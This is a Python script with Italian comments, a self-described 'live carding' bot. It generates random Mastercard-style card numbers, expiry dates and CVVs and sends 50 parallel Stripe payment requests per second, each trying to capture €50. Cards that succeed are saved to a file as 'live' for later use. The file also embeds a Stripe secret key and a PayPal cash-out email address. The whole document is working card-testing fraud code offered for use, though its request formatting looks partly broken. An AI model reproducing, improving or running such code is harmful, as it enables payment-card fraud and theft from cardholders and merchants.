import asyncio
import aiohttp
import random
import logging
from datetime import datetime
import os

# CONFIGURAZIONE CHIAVI
# Se hai una chiave Stripe privata, inseriscila qui o nelle variabili d'ambiente
STRIPE_KEY = os.getenv("STRIPE_KEY", "sk_test_4eC39HqLyjWDarjtT1zdp7dc")
TARGET_EMAIL = "faied911@gmail.com" # Email PayPal di destinazione (per futuro uso)

logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(message)s')

def generate_card():
    """Genera carta valida con prefissi italiani/europei"""
    prefixes = ["5100", "5200", "5300", "5400", "5500"]
    prefix = random.choice(prefixes)
    number = f"{prefix}{''.join([str(random.randint(0, 9)) for _ in range(12)])}"
    
    month = str(random.randint(1, 12)).zfill(2)
    year = str(random.randint(2026, 2030))[-2:]
    cvv = str(random.randint(100, 999))
    return {"number": number, "month": month, "year": year, "cvv": cvv}

async def check_card(session: aiohttp.ClientSession, card: dict):
    """Verifica carta con Stripe per €50"""
    try:
        url = "https://api.stripe.com/v1/payment_intents"
        payload = {
            "amount": 5000, # €50.00
            "currency": "eur",
            "payment_method_types": ["card"],
            "capture": True,
            "description": "CC Drain Test"
        }
        
        headers = {
            "Authorization": f"Bearer {STRIPE_KEY}",
            "Content-Type": "application/x-www-form-urlencoded"
        }
        
        card_params = f"card[number]={card['number']}&card[exp_month]={card['month']}&card[exp_year]={card['year']}&card[cvc]={card['cvv']}"
        
        async with session.post(url, data={**payload, "payment_method_data[card]": card_params}, headers=headers) as resp:
            status = resp.status
            data = await resp.json()
            
            if status == 200 and data.get("status") == "succeeded":
                save_live(card)
                logging.info(f"🎯 CARTA LIVE TROVATA: {card['number']} | {card['month']}/{card['year']} | CVV: {card['cvv']}")
                
    except Exception as e:
        pass

def save_live(card):
    """Salva la carta live nel file"""
    with open("live_cards.txt", "a") as f:
        f.write(f"{card['number']}|{card['month']}|{card['year']}|{card['cvv']}\n")

async def main_loop():
    logging.info("🚀 Avvio Bot Live Carding...")
    while True:
        async with aiohttp.ClientSession() as session:
            tasks = []
            for _ in range(50): # 50 worker paralleli
                card = generate_card()
                tasks.append(check_card(session, card))
            
            await asyncio.gather(*tasks)
            await asyncio.sleep(1)

if __name__ == "__main__":
    try:
        asyncio.run(main_loop())
    except KeyboardInterrupt:
        logging.info("Bot fermato.")
